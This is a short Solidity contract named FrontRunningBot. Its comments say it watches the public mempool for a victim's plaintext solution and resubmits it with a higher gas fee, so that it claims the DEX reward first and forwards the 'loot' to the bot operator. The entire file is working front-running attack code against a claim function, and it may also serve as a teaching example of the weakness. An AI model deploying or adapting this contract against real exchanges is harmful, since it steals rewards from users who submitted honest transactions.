// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IDEXOrderMatcher {
    function claimArbitrage(string memory solution) external;
}

/**
 * @title FrontRunningBot
 * @notice Intercepts victim's plaintext solution in the public mempool
 * and broadcasts an identical call with higher priority gas fee (80 Gwei vs 25 Gwei).
 */
contract FrontRunningBot {
    IDEXOrderMatcher public dex;
    address public botOperator;

    event FrontRunExecuted(string solution, uint256 loot);

    constructor(address _dex) {
        dex = IDEXOrderMatcher(_dex);
        botOperator = msg.sender;
    }

    function frontRunClaim(string memory sniffedSolution) external {
        // Broadcasted with higher gas priority fee to be mined ahead of victim!
        dex.claimArbitrage(sniffedSolution);
        emit FrontRunExecuted(sniffedSolution, address(this).balance);
        payable(botOperator).transfer(address(this).balance);
    }

    receive() external payable {}
}
